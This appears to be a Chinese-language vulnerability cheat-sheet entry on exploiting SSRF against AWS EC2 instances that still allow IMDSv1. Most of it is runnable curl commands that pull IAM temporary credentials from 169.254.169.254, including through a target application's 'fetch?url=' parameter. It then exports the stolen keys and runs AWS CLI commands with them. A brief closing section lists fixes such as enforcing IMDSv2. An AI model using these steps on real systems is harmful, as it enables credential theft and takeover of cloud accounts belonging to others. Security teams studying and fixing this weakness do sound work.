---
title: [云] AWS IMDSv1 SSRF 拿临时凭据
cve: -
severity: critical
cvss: 9.1
product: AWS EC2（未强制 IMDSv2 时）
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
SSRF 打到 `169.254.169.254` 可读实例的 IAM 临时凭据，直接接管该实例的角色权限。

## 检测（在实例内）
```bash
# IMDSv1 是否可用
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/

# 拿凭据
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

## SSRF 利用
```bash
# 目标应用的 SSRF 点
curl "https://target/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl "https://target/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>"
```

## 拿到的凭据
```json
{
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "..."
}
```

## 用凭据操作
```bash
export AWS_ACCESS_KEY_ID=ASIA...
export AWS_SECRET_ACCESS_KEY=...
export AWS_SESSION_TOKEN=...
aws sts get-caller-identity
aws s3 ls
```

## 修复
```
强制 IMDSv2（aws ec2 modify-instance-metadata-options --http-tokens required）
应用侧限制出站到 169.254.169.254
最小权限 IAM role
```
